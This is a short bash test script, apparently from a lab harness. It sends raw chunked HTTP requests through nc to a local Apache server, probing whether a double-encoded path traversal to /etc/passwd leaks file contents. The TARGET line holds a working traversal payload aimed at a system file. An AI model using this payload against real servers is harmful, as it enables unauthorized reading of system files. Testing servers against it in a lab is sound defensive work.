#!/bin/bash
set -u
DIR=test_fp
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"

# fp_case <name> <builder...> — runs the raw request stream and asserts the
# conservative no-leak expectation. Every case here documents a prediction that
# is WRONG: Apache leaks where a reasonable analyst would expect no leak
# (false positive). These intentionally FAIL the assertion.
fp_case() {
    local name="$1"; shift
    local log="$DIR/$name.log"
    { "$@"; } | tee "$DIR/$name.req" | nc localhost "$PORT" > "$log" 2>&1
    check "$name" "$log" no
}

echo "== 1. Surprise leak: chunk extension is accepted, not rejected =="
fp_chunk_ext() { printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n4;ext=1\r\ntest\r\n0\r\n\r\n' "$TARGET" "$PORT"; }
fp_case fp1_chunk_size_extension_tolerated fp_chunk_ext

echo "== 2. Surprise leak: leading-zero chunk size is accepted =="
fp_chunk_lz() { printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n04\r\ntest\r\n0\r\n\r\n' "$TARGET" "$PORT"; }
fp_case fp2_chunk_size_leading_zero fp_chunk_lz

finish